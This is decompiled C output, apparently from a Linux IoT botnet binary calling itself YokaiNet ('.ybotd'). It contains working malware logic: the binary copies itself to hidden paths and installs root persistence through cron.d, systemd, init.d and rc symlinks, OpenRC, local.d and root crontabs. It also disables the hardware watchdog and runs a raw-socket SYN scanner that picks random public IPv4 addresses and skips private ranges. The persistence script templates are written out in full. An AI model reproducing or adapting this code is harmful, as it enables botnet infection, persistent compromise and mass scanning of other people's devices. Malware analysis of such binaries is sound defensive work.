  iVar3 = FUN_00035cac(param_1,0x241,param_3);
  if (-1 < iVar3) {
    iVar4 = FUN_0001b69c(iVar3,param_2,uVar1);
    FUN_00035324(iVar3);
    if (iVar4 != 0) {
      FUN_000352e0(param_1,param_3);
    }
  }
LAB_0001b9c4:
  if (local_1c == *DAT_0001b9f8) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_0001b9fc @ 0001b9fc ----

void FUN_0001b9fc(byte *param_1)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  char *pcVar8;
  undefined1 *unaff_r6;
  undefined1 *puVar9;
  undefined4 *puVar10;
  bool bVar11;
  undefined4 local_273c;
  undefined2 local_2738;
  undefined1 auStack_2728 [11];
  undefined1 local_271d;
  undefined1 auStack_271c [1024];
  undefined1 auStack_231c [1200];
  undefined1 auStack_1e6c [1600];
  undefined1 auStack_182c [2048];
  undefined1 auStack_102c [4096];
  int local_2c;
  
  uVar7 = (uint)*param_1;
  local_2c = *DAT_0001c094;
  if (uVar7 != 0) {
    piVar1 = (int *)FUN_00021688();
    iVar2 = *piVar1;
    iVar3 = 0;
    do {
      while ((*(ushort *)(iVar2 + uVar7 * 2) & 8) != 0) {
LAB_0001ba74:
        iVar6 = iVar3 + 1;
        *(char *)((int)&local_273c + iVar3) = (char)uVar7;
        param_1 = param_1 + 1;
        uVar7 = (uint)*param_1;
        iVar3 = iVar6;
        if (uVar7 == 0) goto LAB_0001be9c;
        if (iVar6 == 0x1f) {
          unaff_r6 = auStack_2728;
          local_271d = 0;
          goto LAB_0001baa4;
        }
      }
      bVar11 = 0x5e < uVar7;
      if (uVar7 != 0x5f) {
        bVar11 = uVar7 != 0x2d;
      }
      if (!bVar11 || (uVar7 == 0x5f || uVar7 == 0x2e)) goto LAB_0001ba74;
      param_1 = param_1 + 1;
      uVar7 = (uint)*param_1;
    } while (uVar7 != 0);
LAB_0001be9c:
    if (iVar3 != 0) {
      unaff_r6 = auStack_2728;
    }
    *(undefined1 *)((int)&local_273c + iVar3) = 0;
    if (iVar3 != 0) goto LAB_0001baa4;
  }
  unaff_r6 = auStack_2728;
  local_273c = DAT_000797cc;
  local_2738 = (undefined2)DAT_000797d0;
LAB_0001baa4:
  puVar10 = (undefined4 *)(unaff_r6 + -0x24);
  pcVar8 = "/usr/local/bin/.ybotd";
  bVar11 = false;
  do {
    iVar3 = FUN_00035ff4("/proc/self/exe",auStack_1e6c,0xff);
    if (0 < iVar3) {
      auStack_1e6c[iVar3] = 0;
      iVar3 = FUN_00031ba8(auStack_1e6c,pcVar8);
      if (iVar3 != 0) goto LAB_0001bb20;
      goto LAB_0001bbf0;
    }
LAB_0001bb20:
    uVar4 = FUN_00033e10();
    FUN_000388ac(auStack_182c,0x140,2,0x140,"%s.tmp.%d",pcVar8,uVar4);
    iVar3 = FUN_00035cac("/proc/self/exe",0);
    if (-1 < iVar3) {
      iVar2 = FUN_00035cac(auStack_182c,0x241,0x1ed);
      if (iVar2 < 0) {
        FUN_00035324(iVar3);
      }
      else {
        do {
          while( true ) {
            iVar6 = FUN_00035f2c(iVar3,auStack_102c,0x1000);
            if (iVar6 == 0) goto LAB_0001bbb4;
            if (iVar6 < 0) break;
            puVar9 = auStack_102c;
            do {
              while (iVar5 = FUN_000360c0(iVar2,puVar9,iVar6), iVar5 < 0) {
                piVar1 = (int *)FUN_0002165c();
                if (*piVar1 != 4) goto LAB_0001bbb4;
              }
              puVar9 = puVar9 + iVar5;
              iVar6 = iVar6 - iVar5;
            } while (iVar6 != 0);
          }
          piVar1 = (int *)FUN_0002165c();
        } while (*piVar1 == 4);
LAB_0001bbb4:
        FUN_00035324(iVar3);
        FUN_00035324(iVar2);
        FUN_000352e0(auStack_182c,0x1ed);
        iVar3 = FUN_000233c8(auStack_182c,pcVar8);
        if (iVar3 != 0) {
          FUN_0003607c(auStack_182c);
          iVar3 = FUN_0003529c(pcVar8,1);
          if (iVar3 != 0) goto LAB_0001bbfc;
        }
LAB_0001bbf0:
        if (!bVar11) {
          FUN_000321b8(s__var_tmp__ybotd_00096568,pcVar8,0xff);
          DAT_00096667 = bVar11;
        }
        bVar11 = true;
      }
    }
LAB_0001bbfc:
    puVar10 = puVar10 + 1;
    pcVar8 = (char *)*puVar10;
    if (pcVar8 == (char *)0x0) {
      if ((!bVar11) && (iVar3 = FUN_0003529c(s__var_tmp__ybotd_00096568,1), iVar3 != 0)) {
        FUN_000321b8(s__var_tmp__ybotd_00096568,"/var/tmp/.ybotd",0xff);
      }
      FUN_000388ac(s__var_tmp__ybotd_pid_0009643c,300,2,300,"%s.pid",s__var_tmp__ybotd_00096568);
      puVar9 = unaff_r6 + -0x14;
      FUN_000388ac(auStack_182c,0x800,2,0x800,
                   "@reboot root /bin/sh -c \'PG=$(cat %s 2>/dev/null); if [ -n \"$PG\" ] && kill -0 \"$PG\" 2>/dev/null; then exit 0; fi; for P in /usr/local/bin/.ybotd /var/tmp/.ybotd /tmp/.ybotd; do if [ -x \"$P\" ]; then \"$P\" %s >/dev/null 2>&1; break; fi; done\'\n* * * * * root /bin/sh -c \'PG=$(cat %s 2>/dev/null); if [ -n \"$PG\" ] && kill -0 \"$PG\" 2>/dev/null; then exit 0; fi; for P in /usr/local/bin/.ybotd /var/tmp/.ybotd /tmp/.ybotd; do if [ -x \"$P\" ]; then \"$P\" %s >/dev/null 2>&1; break; fi; done\'\n"
                   ,s__var_tmp__ybotd_pid_0009643c,puVar9,s__var_tmp__ybotd_pid_0009643c,puVar9);
      FUN_0001b8cc("/etc/cron.d/yokainet",auStack_182c,0x1a4);
      FUN_000388ac(auStack_1e6c,0x640,2,0x640,
                   "[Unit]\nDescription=YokaiNet Agent\nAfter=network-online.target\nWants=network-online.target\n\n[Service]\nType=simple\nEnvironment=YOKAINET_NO_DAEMON=1\nExecStart=%s %s\nRestart=on-failure\nRestartSec=3\n\n[Install]\nWantedBy=multi-user.target\n"
                   ,s__var_tmp__ybotd_00096568,puVar9);
      FUN_0001b8cc("/etc/systemd/system/yokainet.service",auStack_1e6c,0x1a4);
      iVar3 = FUN_0003529c("/etc/systemd/system/multi-user.target.wants",0);
      if (iVar3 == 0) {
        FUN_0003607c("/etc/systemd/system/multi-user.target.wants/yokainet.service");
        FUN_00036038("/etc/systemd/system/yokainet.service",
                     "/etc/systemd/system/multi-user.target.wants/yokainet.service");
      }
      FUN_000388ac(auStack_102c,0x800,2,0x800,
                   "#!/bin/sh\n### BEGIN INIT INFO\n# Provides: yokainet\n# Required-Start: $network $remote_fs\n# Required-Stop: $network $remote_fs\n# Default-Start: 2 3 4 5\n# Default-Stop: 0 1 6\n# Short-Description: YokaiNet Agent\n### END INIT INFO\nPID=%s\ndo_stop() { if [ -f \"$PID\" ]; then kill \"$(cat \"$PID\")\" 2>/dev/null; fi; }\ndo_start() {\n  if [ -f \"$PID\" ] && kill -0 \"$(cat \"$PID\")\" 2>/dev/null; then exit 0; fi\n  for P in /usr/local/bin/.ybotd /var/tmp/.ybotd /tmp/.ybotd; do\n    if [ -x \"$P\" ]; then \"$P\" %s >/dev/null 2>&1 & break; fi\n  done\n}\ncase \"$1\" in\n stop) do_stop ;;\n restart) do_stop; sleep 1; do_start ;;\n start|\"\") do_start ;;\n *) exit 0 ;;\nesac\nexit 0\n"
                   ,s__var_tmp__ybotd_pid_0009643c,puVar9);
      FUN_0001b8cc("/etc/init.d/yokainet",auStack_102c,0x1ed);
      iVar3 = FUN_0003529c("/etc/init.d",0);
      if (iVar3 == 0) {
        FUN_0003607c("/etc/init.d/S99yokainet");
        FUN_00036038("/etc/init.d/yokainet","/etc/init.d/S99yokainet");
      }
      puVar10 = (undefined4 *)&UNK_00081b68;
      pcVar8 = "/etc/rc2.d";
      do {
        iVar3 = FUN_0003529c(pcVar8,0);
        if (iVar3 == 0) {
          FUN_000388ac(auStack_231c,0x80,2,0x80,"%s/S99yokainet",pcVar8);
          FUN_0003607c(auStack_231c);
          FUN_00036038("/etc/init.d/yokainet",auStack_231c);
        }
        puVar10 = puVar10 + 1;
        pcVar8 = (char *)*puVar10;
      } while (pcVar8 != (char *)0x0);
      iVar3 = FUN_0003529c("/etc/runlevels/default",0);
      if (iVar3 == 0) {
        FUN_0003607c("/etc/runlevels/default/yokainet");
        FUN_00036038("/etc/init.d/yokainet","/etc/runlevels/default/yokainet");
      }
      iVar3 = FUN_0003529c("/etc/rc.d",0);
      if (iVar3 == 0) {
        FUN_0003607c("/etc/rc.d/S99yokainet");
        FUN_00036038("/etc/init.d/yokainet","/etc/rc.d/S99yokainet");
      }
      FUN_000388ac(auStack_271c,0x400,2,0x400,
                   "#!/bin/sh\nPG=$(cat %s 2>/dev/null)\nif [ -n \"$PG\" ] && kill -0 \"$PG\" 2>/dev/null; then exit 0; fi\nfor P in /usr/local/bin/.ybotd /var/tmp/.ybotd /tmp/.ybotd; do\n  if [ -x \"$P\" ]; then \"$P\" %s >/dev/null 2>&1 & break; fi\ndone\nexit 0\n"
                   ,s__var_tmp__ybotd_pid_0009643c,puVar9);
      FUN_00035b00("/etc/local.d",0x1ed);
      FUN_0001b8cc("/etc/local.d/yokainet.start",auStack_271c,0x1ed);
      FUN_000388ac(auStack_231c,0x4b0,2,0x4b0,
                   "* * * * * /bin/sh -c \'PG=$(cat %s 2>/dev/null); if [ -n \"$PG\" ] && kill -0 \"$PG\" 2>/dev/null; then exit 0; fi; for P in /usr/local/bin/.ybotd /var/tmp/.ybotd /tmp/.ybotd; do if [ -x \"$P\" ]; then \"$P\" %s >/dev/null 2>&1; break; fi; done\'"
                   ,s__var_tmp__ybotd_pid_0009643c,puVar9);
      iVar3 = FUN_0003529c("/var/spool/cron/crontabs",0);
      if (iVar3 == 0) {
        FUN_0001b774("/var/spool/cron/crontabs/root",auStack_231c);
      }
      iVar3 = FUN_0003529c("/etc/crontabs",0);
      if (iVar3 == 0) {
        FUN_0001b774("/etc/crontabs/root",auStack_231c);
      }
      if (local_2c == *DAT_0001c094) {
        return;
      }
      FUN_00038940();
    }
  } while( true );
}

// ---- FUN_0001c098 @ 0001c098 ----

void FUN_0001c098(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 uStack_28;
  int iStack_24;
  undefined4 uStack_1c;
  
  FUN_00037804(1,9,0,0);
  iVar1 = FUN_00033e30();
  if (iVar1 != 1) {
    if (-1 < DAT_0009666c) {
      FUN_00035324();
      DAT_0009666c = -1;
    }
    if (-1 < DAT_00096438) {
      FUN_00035324();
      DAT_00096438 = -1;
    }
    return;
  }
  FUN_00033844(0);
  uStack_1c = 0;
  iStack_24 = *DAT_0001c380;
  DAT_000976e0 = FUN_00033878();
  if (DAT_000976e0 < 1 && DAT_000976e0 != -1) {
    FUN_0001c098();
    uStack_28 = 1;
    thunk_FUN_0001d850(0x14);
    thunk_FUN_0001d850(0x15);
    thunk_FUN_0001d850(0x16);
    thunk_FUN_0001d850(0x17);
    thunk_FUN_0001d850(0x18);
    thunk_FUN_0001d850(0x19);
    thunk_FUN_0001d850(0x1a);
    thunk_FUN_0001d850(0x1b);
    thunk_FUN_0001d850(0x1c);
    uVar2 = FUN_0001e5b0(0x14,0);
    iVar1 = FUN_00035cac(uVar2,2);
    if (iVar1 == -1) {
      uVar2 = FUN_0001e5b0(0x15,0);
      iVar1 = FUN_00035cac(uVar2,2);
      if (iVar1 == -1) {
        uVar2 = FUN_0001e5b0(0x16,0);
        iVar1 = FUN_00035cac(uVar2,2);
        if (iVar1 == -1) {
          uVar2 = FUN_0001e5b0(0x17,0);
          iVar1 = FUN_00035cac(uVar2,2);
          if (iVar1 == -1) {
            uVar2 = FUN_0001e5b0(0x18,0);
            iVar1 = FUN_00035cac(uVar2,2);
            if (iVar1 == -1) {
              uVar2 = FUN_0001e5b0(0x19,0);
              iVar1 = FUN_00035cac(uVar2,2);
              if (iVar1 == -1) {
                uVar2 = FUN_0001e5b0(0x1a,0);
                iVar1 = FUN_00035cac(uVar2,2);
                if (iVar1 == -1) {
                  uVar2 = FUN_0001e5b0(0x1b,0);
                  iVar1 = FUN_00035cac(uVar2,2);
                  if (iVar1 == -1) {
                    uVar2 = FUN_0001e5b0(0x1c,0);
                    iVar1 = FUN_00035cac(uVar2,2);
                    if (iVar1 == -1) {
                      thunk_FUN_0001d850(0x14);
                      thunk_FUN_0001d850(0x15);
                      thunk_FUN_0001d850(0x16);
                      thunk_FUN_0001d850(0x17);
                      thunk_FUN_0001d850(0x18);
                      thunk_FUN_0001d850(0x19);
                      thunk_FUN_0001d850(0x1a);
                      thunk_FUN_0001d850(0x1b);
                      thunk_FUN_0001d850(0x1c);
                      FUN_00022258(0);
                      goto LAB_0001c37c;
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
    FUN_00036f5c(iVar1,0x80045704,&uStack_28);
    do {
      FUN_00036f5c(iVar1,0x80045705,0);
      FUN_0003482c(10);
    } while( true );
  }
  if (iStack_24 == *DAT_0001c380) {
    return;
  }
LAB_0001c37c:
  FUN_00038940();
}

// ---- FUN_0001c118 @ 0001c118 ----

void FUN_0001c118(void)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_0001c380;
  DAT_000976e0 = FUN_00033878();
  if (0 < DAT_000976e0 || DAT_000976e0 == -1) {
    if (local_14 == *DAT_0001c380) {
      return;
    }
LAB_0001c37c:
    FUN_00038940();
  }
  FUN_0001c098();
  local_18 = 1;
  thunk_FUN_0001d850(0x14);
  thunk_FUN_0001d850(0x15);
  thunk_FUN_0001d850(0x16);
  thunk_FUN_0001d850(0x17);
  thunk_FUN_0001d850(0x18);
  thunk_FUN_0001d850(0x19);
  thunk_FUN_0001d850(0x1a);
  thunk_FUN_0001d850(0x1b);
  thunk_FUN_0001d850(0x1c);
  uVar1 = FUN_0001e5b0(0x14,0);
  iVar2 = FUN_00035cac(uVar1,2);
  if (iVar2 == -1) {
    uVar1 = FUN_0001e5b0(0x15,0);
    iVar2 = FUN_00035cac(uVar1,2);
    if (iVar2 == -1) {
      uVar1 = FUN_0001e5b0(0x16,0);
      iVar2 = FUN_00035cac(uVar1,2);
      if (iVar2 == -1) {
        uVar1 = FUN_0001e5b0(0x17,0);
        iVar2 = FUN_00035cac(uVar1,2);
        if (iVar2 == -1) {
          uVar1 = FUN_0001e5b0(0x18,0);
          iVar2 = FUN_00035cac(uVar1,2);
          if (iVar2 == -1) {
            uVar1 = FUN_0001e5b0(0x19,0);
            iVar2 = FUN_00035cac(uVar1,2);
            if (iVar2 == -1) {
              uVar1 = FUN_0001e5b0(0x1a,0);
              iVar2 = FUN_00035cac(uVar1,2);
              if (iVar2 == -1) {
                uVar1 = FUN_0001e5b0(0x1b,0);
                iVar2 = FUN_00035cac(uVar1,2);
                if (iVar2 == -1) {
                  uVar1 = FUN_0001e5b0(0x1c,0);
                  iVar2 = FUN_00035cac(uVar1,2);
                  if (iVar2 == -1) {
                    thunk_FUN_0001d850(0x14);
                    thunk_FUN_0001d850(0x15);
                    thunk_FUN_0001d850(0x16);
                    thunk_FUN_0001d850(0x17);
                    thunk_FUN_0001d850(0x18);
                    thunk_FUN_0001d850(0x19);
                    thunk_FUN_0001d850(0x1a);
                    thunk_FUN_0001d850(0x1b);
                    thunk_FUN_0001d850(0x1c);
                    FUN_00022258(0);
                    goto LAB_0001c37c;
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  FUN_00036f5c(iVar2,0x80045704,&local_18);
  do {
    FUN_00036f5c(iVar2,0x80045705,0);
    FUN_0003482c(10);
  } while( true );
}

// ---- FUN_0001c384 @ 0001c384 ----

void FUN_0001c384(void)

{
  uint uVar1;
  uint uVar2;
  
  DAT_000976f0 = FUN_000330ec(0);
  uVar1 = FUN_00033e10();
  uVar2 = FUN_00033e30();
  DAT_000976ec = uVar1 ^ uVar2;
  DAT_000976e8 = FUN_00033044();
  DAT_000976e4 = uVar1 ^ uVar2 ^ DAT_000976e8;
  return;
}

// ---- FUN_0001c3dc @ 0001c3dc ----

void FUN_0001c3dc(void)

{
  uint uVar1;
  
  uVar1 = DAT_000976f0;
  DAT_000976f0 = DAT_000976ec;
  uVar1 = uVar1 ^ uVar1 << 0xb;
  DAT_000976ec = DAT_000976e8;
  DAT_000976e8 = DAT_000976e4;
  DAT_000976e4 = DAT_000976e4 ^ DAT_000976e4 >> 0x13 ^ uVar1 ^ uVar1 >> 8;
  return;
}

// ---- FUN_0001c430 @ 0001c430 ----

void FUN_0001c430(uint *param_1,int param_2)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  
  if (param_2 < 1) {
    return;
  }
  bVar1 = false;
  uVar2 = DAT_000976f0;
  uVar3 = DAT_000976ec;
  uVar4 = DAT_000976e8;
  uVar5 = DAT_000976e4;
  while( true ) {
    uVar6 = uVar2 ^ uVar2 << 0xb;
    if (param_2 < 4) {
      if (param_2 == 1) {
        if (!bVar1) {
          uVar4 = DAT_000976e8;
          uVar3 = DAT_000976ec;
          uVar5 = DAT_000976e4;
          uVar2 = DAT_000976f0;
        }
        DAT_000976e8 = uVar5;
        DAT_000976f0 = uVar3;
        uVar2 = uVar2 ^ uVar2 << 0xb;
        DAT_000976e4 = DAT_000976e8 ^ DAT_000976e8 >> 0x13 ^ uVar2 ^ uVar2 >> 8;
        DAT_000976ec = uVar4;
        *(char *)param_1 = (char)DAT_000976e4;
        return;
      }
      param_2 = param_2 + -2;
      uVar6 = uVar5 ^ uVar5 >> 0x13 ^ uVar6 ^ uVar6 >> 8;
      *(short *)param_1 = (short)uVar6;
      param_1 = (uint *)((int)param_1 + 2);
    }
    else {
      param_2 = param_2 + -4;
      uVar6 = uVar5 ^ uVar5 >> 0x13 ^ uVar6 ^ uVar6 >> 8;
      *param_1 = uVar6;
      param_1 = param_1 + 1;
    }
    if (param_2 == 0) break;
    bVar1 = true;
    uVar2 = uVar3;
    uVar3 = uVar4;
    uVar4 = uVar5;
    uVar5 = uVar6;
  }
  DAT_000976e4 = uVar6;
  DAT_000976e8 = uVar5;
  DAT_000976ec = uVar4;
  DAT_000976f0 = uVar3;
  return;
}

// ---- FUN_0001c558 @ 0001c558 ----
void FUN_0001c558(char *param_1,int param_2)

{
  uint uVar1;
  uint uVar2;
  char *pcVar3;
  char *pcVar4;
  char local_50 [4];
  char acStack_4c [4];
  char acStack_48 [4];
  char acStack_44 [4];
  char local_40 [4];
  char acStack_3c [4];
  char acStack_38 [4];
  char acStack_34 [4];
  undefined1 local_30;
  int local_2c;
  
  local_2c = *DAT_0001c688;
  local_50 = (char  [4])s_abcdefghijklmnopqrstuvw012345678_0007a508._0_4_;
  acStack_4c = (char  [4])s_abcdefghijklmnopqrstuvw012345678_0007a508._4_4_;
  acStack_48 = (char  [4])s_abcdefghijklmnopqrstuvw012345678_0007a508._8_4_;
  acStack_44 = (char  [4])s_abcdefghijklmnopqrstuvw012345678_0007a508._12_4_;
  local_40 = (char  [4])s_abcdefghijklmnopqrstuvw012345678_0007a508._16_4_;
  acStack_3c = (char  [4])s_abcdefghijklmnopqrstuvw012345678_0007a508._20_4_;
  acStack_38 = (char  [4])s_abcdefghijklmnopqrstuvw012345678_0007a508._24_4_;
  acStack_34 = (char  [4])s_abcdefghijklmnopqrstuvw012345678_0007a508._28_4_;
  local_30 = (char)ram0x0007a528;
  uVar1 = DAT_000976ec;
  uVar2 = DAT_000976f0;
  if (0 < param_2) {
    do {
      DAT_000976ec = DAT_000976e8;
      DAT_000976e8 = DAT_000976e4;
      DAT_000976f0 = uVar1;
      uVar2 = uVar2 ^ uVar2 << 0xb;
      DAT_000976e4 = DAT_000976e8 ^ DAT_000976e8 >> 0x13 ^ uVar2 ^ uVar2 >> 8;
      if (param_2 < 4) {
        param_2 = param_2 + -1;
        *param_1 = local_50[DAT_000976e4 & 0x1f];
        param_1 = param_1 + 1;
      }
      else {
        pcVar3 = param_1 + 4;
        uVar1 = DAT_000976e4;
        pcVar4 = param_1;
        do {
          uVar2 = uVar1 & 0xff;
          uVar1 = uVar1 >> 8;
          param_1 = pcVar4 + 1;
          *pcVar4 = local_50[uVar2 >> 3];
          pcVar4 = param_1;
        } while (param_1 != pcVar3);
        param_2 = param_2 + -4;
      }
      uVar1 = DAT_000976ec;
      uVar2 = DAT_000976f0;
    } while (param_2 != 0);
  }
  if (local_2c == *DAT_0001c688) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_0001c68c @ 0001c68c ----

void FUN_0001c68c(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_0001c790;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x438);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_000976f4;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 3U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 3U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_0001c790) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_0001c794 @ 0001c794 ----

void FUN_0001c794(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_0001c7cc @ 0001c7cc ----
void FUN_0001c7cc(undefined4 param_1,undefined4 param_2)

{
  longlong lVar1;
  undefined2 uVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  byte *pbVar6;
  undefined4 uVar7;
  uint uVar8;
  int iVar9;
  uint uVar10;
  uint *puVar11;
  byte *pbVar12;
  int *piVar14;
  uint unaff_r7;
  uint uVar15;
  undefined4 uVar16;
  int *unaff_r8;
  int *piVar17;
  uint *puVar18;
  undefined *unaff_r10;
  uint unaff_r11;
  uint uVar19;
  longlong lVar20;
  undefined4 *puVar21;
  uint local_758;
  uint local_754;
  undefined1 *local_750;
  uint local_74c;
  uint local_748;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  byte *pbVar13;
  
  local_2c = *DAT_0001d354;
  local_734 = 0;
  DAT_00097724 = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_00097724 || DAT_00097724 == -1) {
    if (local_2c == *DAT_0001d354) {
      return;
    }
    FUN_00038940();
  }
  piVar14 = &DAT_0009a6e8;
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_000976f4 = FUN_000330ec(0);
  iVar3 = FUN_000300c0(0x100,0x2b68);
  iVar9 = 0;
  DAT_0009a6e0 = iVar3;
  do {
    *(undefined4 *)(iVar3 + 8 + iVar9 * 4) = 0;
    *(undefined4 *)(iVar3 + iVar9 * 4) = 0xffffffff;
    *(undefined4 *)(iVar3 + 0x2b64 + iVar9 * 4) = 0;
    iVar9 = iVar9 + 0xada;
  } while (iVar9 != 0xada00);
  piVar17 = &DAT_00097720;
  local_734 = 0x100;
  iVar9 = FUN_00038790(2,3,6);
  DAT_00097720 = iVar9;
  if (iVar9 != -1) {
    uVar4 = FUN_000353dc(iVar9,3,0);
    FUN_000353dc(iVar9,4,uVar4 | 0x800);
    local_734 = 1;
    iVar9 = FUN_000385e0(DAT_00097720,0,3,&local_734,4);
    if (iVar9 == 0) {
      do {
        uVar4 = FUN_0001c3dc();
        local_758 = uVar4 & 0xffff;
      } while (((uVar4 & 0xff) << 8 | uVar4 >> 8 & 0xff) < 0x400);
      DAT_000976f8 = 0x45;
      unaff_r10 = &DAT_00096670;
      DAT_000976fa = 0x2800;
      DAT_000976fc = FUN_0001c3dc();
      unaff_r11 = 0x18409;
      DAT_0009770c = (undefined2)uVar4;
      DAT_00097718 = DAT_00097718 & 0xf | 0x50;
      DAT_00097700 = 0x640;
      DAT_0009770e = 0x85ce;
      DAT_0009771a = FUN_0001c3dc();
      DAT_00097719 = DAT_00097719 | 2;
      local_750 = &DAT_000976f8;
      local_74c = 0xaaaaaaab;
      local_748 = 0x2000009d;
      unaff_r8 = piVar14;
      goto LAB_0001ca00;
    }
    FUN_00035324(DAT_00097720);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      lVar20 = FUN_0001c3dc();
      iVar9 = *unaff_r8;
      *(short *)(local_750 + 4) = (short)lVar20;
      *(int *)(local_750 + 0xc) = iVar9;
      do {
        do {
          do {
            while( true ) {
              uVar4 = FUN_0001c3dc((int)lVar20,(int)((ulonglong)lVar20 >> 0x20));
              FUN_000330ec(0);
              FUN_00022320();
              uVar15 = thunk_FUN_0002257c();
              uVar7 = (undefined4)((ulonglong)uVar15 * (ulonglong)local_74c);
              uVar19 = *(uint *)(unaff_r10 +
                                (uVar15 + (uint)((ulonglong)uVar15 * (ulonglong)local_74c >> 0x22) *
                                          -6) * 4);
              uVar10 = uVar19 & 0xff;
              if (0x10 < uVar10) break;
              lVar20 = CONCAT44(unaff_r11 >> uVar10,uVar15);
              if ((unaff_r11 >> uVar10 & 1) == 0) {
                uVar8 = (uVar4 << 0x10) >> 0x18;
LAB_0001cdf0:
                uVar15 = (uint)(uVar10 == 100);
                if (uVar8 < 0x40) {
                  uVar15 = 0;
                }
                if (uVar15 == 0) {
                  lVar20 = CONCAT44(uVar8,uVar15);
                  if (uVar10 != 0xa9 || uVar8 != 0xff) {
                    uVar15 = (uint)(uVar10 == 0xc6);
                    if (uVar8 < 0x12) {
                      uVar15 = 0;
                    }
                    lVar1 = CONCAT44(local_748,uVar15);
                    if (uVar15 == 0) {
                      lVar20 = CONCAT44(uVar8,uVar15);
                      if (uVar10 < 0xe0) {
                        if (uVar10 < 0x38) {
                          if (uVar10 < 0x1a) {
                            if (0x10 < uVar10 - 6) goto LAB_0001ce14;
                            uVar15 = 0x6008c0 >> uVar10;
                            lVar1 = (ulonglong)uVar15 << 0x20;
                          }
                          else {
                            uVar15 = local_748 >> (uVar10 - 0x1a & 0xff);
                          }
                          lVar20 = lVar1;
                          if ((uVar15 & 1) == 0) goto LAB_0001ce14;
                        }
                        else {
                          lVar20 = CONCAT44(uVar8,uVar15);
                          if (1 < (uVar10 + 0x2a & 0xff)) goto LAB_0001ce14;
                        }
                      }
                    }
                    else {
                      lVar20 = CONCAT44(uVar8,uVar15);
                      if (0x13 < uVar8) goto LAB_0001ce14;
                    }
                  }
                }
                else {
                  lVar20 = CONCAT44(uVar8,uVar15);
                  if (0x7e < uVar8) goto LAB_0001ce14;
                }
              }
            }
            lVar20 = CONCAT44(uVar7,uVar15);
          } while ((uVar10 == 0x38) || (lVar20 = CONCAT44(uVar7,uVar15), uVar10 == 0x7f));
          uVar8 = (uVar4 << 0x10) >> 0x18;
          lVar20 = CONCAT44(uVar8,uVar15);
        } while (uVar10 == 0xc0 && uVar8 == 0xa8);
        uVar15 = (uint)(uVar10 == 0xac);
        if (uVar8 < 0x10) {
          uVar15 = 0;
        }
        lVar20 = CONCAT44(uVar8,uVar15);
        if (uVar15 == 0) goto LAB_0001cdf0;
      } while (uVar8 < 0x20);
LAB_0001ce14:
      *(undefined2 *)(local_750 + 10) = 0;
      *(uint *)(local_750 + 0x10) =
           uVar4 & 0xff000000 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
           uVar19 & 0xff;
      uVar2 = FUN_00012e74(local_750,0x14);
      iVar9 = DAT_0001d358;
      *(undefined2 *)(local_750 + 10) = uVar2;
      *(undefined4 *)(local_750 + 0x18) = *(undefined4 *)(local_750 + 0x10);
      *(undefined2 *)(local_750 + 0x24) = 0;
      *(undefined2 *)(local_750 + 0x16) = 0x85ce;
      uVar2 = FUN_00012ed4(iVar9 + -0x14,iVar9,0x1400,0x14);
      *(undefined2 *)(local_750 + 0x24) = uVar2;
      local_694 = *(undefined4 *)(local_750 + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(local_750 + 0x16),2);
      FUN_000384fc(*piVar14,local_750,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      piVar17 = piVar14;
      local_754 = unaff_r7;
    } while (local_734 < 0x314);
    do {
      iVar9 = 0;
      piVar14 = (int *)FUN_0002165c();
      while( true ) {
        do {
          *piVar14 = 0;
          uVar4 = FUN_00038344(*piVar17,auStack_618,0x5ea,0x4000,0,0);
          iVar3 = DAT_0009a6e0;
          if (((int)uVar4 < 1) || (*piVar14 == 0xb)) goto LAB_0001cb34;
        } while ((((uVar4 < 0x28) ||
